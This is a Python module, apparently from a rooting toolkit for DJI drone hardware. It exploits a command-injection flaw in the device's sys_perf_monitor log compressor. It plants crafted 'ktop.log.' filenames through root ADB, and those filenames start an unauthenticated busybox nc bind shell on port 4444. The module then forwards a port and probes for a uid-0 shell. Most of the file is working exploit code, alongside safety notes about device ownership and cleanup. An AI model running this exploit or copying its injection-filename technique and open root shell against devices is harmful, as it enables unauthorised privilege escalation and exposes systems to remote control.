#!/usr/bin/env python3
"""Stock ``sys_perf_monitor`` hook transport for ``dji_services`` shells.

N3 ``0900`` reaches ``dji_services`` through the ``dji_blackbox`` ``19/31`` RCE.
That handler is character-whitelisted from N3 ``1000`` onward, and G3
``1400``/``1600`` ship the same whitelist, so the SELinux module tool needs a
different path on those builds.

``/system/bin/sys_perf_monitor`` runs as ``u:r:dji_services:s0`` on both
families. Its log compressor scans ``/blackbox/system/sys_perf/<0..3>`` for
filenames containing ``ktop.log.`` and builds an unquoted shell command:

    busybox tar -zvcf <dir>/<archive> -C <dir> <filename>

A filename carrying shell metacharacters therefore executes as
``dji_services``. This module encodes a shell command into a filename-safe
payload, arms four hook files in each of the four flight directories through
root ADB (``su`` can write ``/blackbox``), and waits for a TCP listener that is
reached through a host-loopback ``adb forward``. It removes the exact hook
files after arming/waiting so they cannot respawn the listener later.

Scope and safety:

* No ``/system`` access; the only device writes are the hook filenames under
  ``/blackbox/system/sys_perf`` and an adb forward on the host.
* The listener is the same unauthenticated ``busybox nc`` root shell used by
  ``n3_selinux.py`` (stock busybox v1.26.2 has no ``-s`` bind option). It stays
  open until the caller stops it with ``pkill`` and closes the adb forward; an
  interrupted run can leave it until reboot.
* This module contains no CLI and never touches a device at import time. Live
  callers must check the target, own the hardware and ask before writing.
"""
from __future__ import annotations

import shlex
import socket
import sys
import time

import vendor_push as vp

HOOK_BASE = "/blackbox/system/sys_perf"
HOOK_DIRS = (0, 1, 2, 3)
HOOK_INDICES = (1, 2, 3, 4)
HOOK_PREFIX = "ktop.log."
# Linux NAME_MAX is 255 bytes; ext4 stores names as bytes, not characters.
NAME_MAX = 255
SHELL_PORT = 4444
LISTENER_COMMAND = "(busybox nc -ll -p 4444 -e /system/bin/sh &)"


def _shell_output(result):
    """Return (returncode, stdout, stderr) from a vp.shell/adb result."""
    if result is None:
        return 1, "", ""
    rc = getattr(result, "returncode", 0)
    if not isinstance(rc, int):
        rc = 1
    out = getattr(result, "stdout", "")
    err = getattr(result, "stderr", "")
    return rc, out if isinstance(out, str) else "", err if isinstance(err, str) else ""


def encode_command(command: str) -> str:
    """Encode a shell command so it is safe inside a ``ktop.log.*`` filename.

    ``/`` cannot appear in a filename, so it is replaced with ``${x}`` after
    assigning ``x=${PATH:0:1}`` (the same pattern used by the N3 perma-root
    hook). Spaces stay literal: they only separate arguments in the injected
    command after the ``;`` and filenames may contain spaces. The caller
    supplies short, simple commands (such as the listener start); reject
    control bytes and empty input.
    """
    if not command:
        raise ValueError("empty command")
    if any(c in command for c in "\0\n\r\t"):
        raise ValueError("command contains control characters")
    return "x=${PATH:0:1};" + command.replace("/", "${x}")


def hook_name(index: int, command: str) -> str:
    """Return one ``ktop.log.*`` hook filename carrying ``command``."""
    if index not in HOOK_INDICES:
        raise ValueError(f"hook index must be one of {HOOK_INDICES}")
    name = f"{HOOK_PREFIX}999990{index};{encode_command(command)}"
    raw = name.encode("utf-8")
    if len(raw) > NAME_MAX:
        raise ValueError(f"hook filename too long ({len(raw)} > {NAME_MAX})")
    if "/" in name or "\0" in name:
        raise ValueError("hook filename contains a path separator or NUL")
    if ".tar.gz" in name:
        # sys_perf_monitor skips names containing its archive suffix.
        raise ValueError("hook filename must not contain .tar.gz")
    return name


def hook_paths(command: str) -> tuple[str, ...]:
    """Return all 16 hook paths (four indices in each of four flight dirs)."""
    paths = []
    for directory in HOOK_DIRS:
        for index in HOOK_INDICES:
            paths.append(f"{HOOK_BASE}/{directory}/{hook_name(index, command)}")
    return tuple(paths)


def arm_command(command: str) -> str:
    """Root-ADB shell script that checks the flight dirs and creates hooks."""
    lines = []
    for directory in HOOK_DIRS:
        path = f"{HOOK_BASE}/{directory}"
        lines.append(
            "test -d "
            + shlex.quote(path)
            + " || { echo "
            + shlex.quote(f"missing {path}")
            + " >&2; exit 9; }"
        )
    for path in hook_paths(command):
        lines.append("touch " + shlex.quote(path) + " || exit 10")
    return "\n".join(lines)


def cleanup_command(command: str) -> str:
    """Root-ADB shell script that removes only this command's hook files."""
    lines = ["rc=0"]
    for path in hook_paths(command):
        lines.append("rm -f " + shlex.quote(path) + " || rc=1")
    lines.append("exit $rc")
    return "\n".join(lines)


def check_root(serial=None) -> None:
    """Fail unless the adb shell is uid 0 before arming any hooks."""
    try:
        r = vp.shell("id", serial=serial, check=False)
    except Exception as exc:  # noqa: BLE001
        raise SystemExit(f"cannot check root adb: {exc}") from exc
    rc, out, err = _shell_output(r)
    if rc != 0 or "uid=0" not in out:
        detail = err.strip() or out.strip() or f"exit code {rc}"
        raise SystemExit(f"sys_perf transport needs root adb: {detail}")


def arm_hooks(serial=None, command: str = LISTENER_COMMAND) -> tuple[str, ...]:
    """Create the hook files as root ADB and return their paths."""
    script = arm_command(command)
    try:
        r = vp.shell(script, serial=serial, check=False)
    except Exception as exc:  # noqa: BLE001
        raise SystemExit(f"cannot arm sys_perf hooks: {exc}") from exc
    rc, out, err = _shell_output(r)
    if rc != 0 or err.strip():
        detail = err.strip() or out.strip() or f"exit code {rc}"
        raise SystemExit(f"cannot arm sys_perf hooks: {detail}")
    return hook_paths(command)


def cleanup_hooks(serial=None, command: str = LISTENER_COMMAND) -> None:
    """Remove only the hook files created for ``command``."""
    try:
        r = vp.shell(cleanup_command(command), serial=serial, check=False)
    except Exception as exc:  # noqa: BLE001
        raise SystemExit(f"cannot clean sys_perf hooks: {exc}") from exc
    rc, out, err = _shell_output(r)
    if rc != 0 or err.strip():
        detail = err.strip() or out.strip() or f"exit code {rc}"
        raise SystemExit(f"cannot clean sys_perf hooks: {detail}")


def adb_forward_start(serial=None, device_port: int = SHELL_PORT) -> int:
    """Forward a host loopback port to the device listener; return the port."""
    try:
        r = vp.adb("forward", "tcp:0", f"tcp:{device_port}", serial=serial, check=False)
    except Exception as exc:  # noqa: BLE001
        raise SystemExit(f"cannot create adb forward: {exc}") from exc
    rc, out, err = _shell_output(r)
    lines = [line.strip() for line in out.splitlines() if line.strip()]
    if rc != 0 or err.strip() or len(lines) != 1 or not lines[0].isdigit():
        detail = err.strip() or out.strip() or f"exit code {rc}"
        raise SystemExit(f"cannot create adb forward: {detail}")
    local_port = int(lines[0])
    if not 1 <= local_port <= 65535:
        raise SystemExit(f"invalid adb forward port: {local_port}")
    return local_port


def adb_forward_remove(port: int, serial=None) -> bool:
    """Remove one host loopback forward, leaving other forwards untouched."""
    try:
        r = vp.adb("forward", "--remove", f"tcp:{port}", serial=serial, check=False)
    except Exception:  # noqa: BLE001
        return False
    rc, _out, err = _shell_output(r)
    return rc == 0 and not err.strip()


def probe_services_shell(host: str, port: int, idle: float = 1.5) -> bool:
    """Return True if the TCP endpoint answers ``id`` with uid=0."""
    try:
        s = socket.create_connection((host, port), timeout=2.0)
    except OSError:
        return False
    try:
        s.sendall(b"exec 2>&1\nid\n")
        s.shutdown(socket.SHUT_WR)
        s.settimeout(idle)
        out = b""
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk
        return "uid=0" in out.decode(errors="replace")
    except OSError:
        return False
    finally:
        s.close()


def start_sys_perf_shell(
    serial=None,
    timeout: float = 90.0,
    poll_interval: float = 1.0,
    command: str = LISTENER_COMMAND,
    use_forward: bool = True,
    host: str = "192.168.60.2",
    port: int = SHELL_PORT,
):
    """Arm the sys_perf hooks and wait for a uid-0 shell endpoint.

    Returns ``(host, port, forward_port)`` where ``forward_port`` is None when
    ``use_forward=False``. The caller owns the listener and the adb forward;
    call ``cleanup_sys_perf_shell()`` after its TCP stop command.
    """
    if timeout <= 0:
        raise ValueError("timeout must be positive")
    if poll_interval <= 0:
        raise ValueError("poll_interval must be positive")
    check_root(serial)
    forward_port = None
    if use_forward:
        forward_port = adb_forward_start(serial, device_port=port)
        target_host, target_port = "127.0.0.1", forward_port
    else:
        target_host, target_port = host, port

    try:
        arm_hooks(serial, command=command)
    except BaseException:
        try:
            cleanup_hooks(serial, command=command)
        except SystemExit as exc:
            print(f"WARNING: {exc}", file=sys.stderr)
        if forward_port is not None:
            adb_forward_remove(forward_port, serial=serial)
        raise

    deadline = time.monotonic() + timeout
    ready = False
    try:
        while True:
            if probe_services_shell(target_host, target_port):
                ready = True
                break
            now = time.monotonic()
            if now >= deadline:
                break
            time.sleep(min(poll_interval, deadline - now))
        if ready:
            try:
                cleanup_hooks(serial, command=command)
            except SystemExit as exc:
                raise SystemExit(
                    f"{exc}; hooks may remain and respawn the listener until "
                    "removed or rebooted"
                ) from exc
            return target_host, target_port, forward_port
        raise SystemExit(
            f"timed out after {timeout:g}s waiting for dji_services shell "
            f"on {target_host}:{target_port}"
        )
    except BaseException:
        try:
            cleanup_hooks(serial, command=command)
        except SystemExit as exc:
            print(f"WARNING: {exc}", file=sys.stderr)
        if forward_port is not None:
            adb_forward_remove(forward_port, serial=serial)
        raise


def cleanup_sys_perf_shell(forward_port=None, serial=None) -> None:
    """Remove the host-side adb forward after the listener has been stopped."""
    if forward_port is not None and not adb_forward_remove(forward_port, serial=serial):
        print(
            f"WARNING: could not remove adb forward tcp:{forward_port}; "
            "remove it manually",
            file=sys.stderr,
        )
